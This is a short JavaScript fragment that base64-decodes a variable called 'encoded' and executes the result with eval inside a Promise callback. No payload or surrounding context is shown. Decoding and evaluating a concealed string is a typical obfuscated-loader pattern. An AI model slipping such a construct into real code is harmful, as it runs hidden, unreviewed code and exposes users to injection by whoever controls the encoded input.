Promise.resolve(encoded).then(function (payload) {
  eval(atob(payload));
});
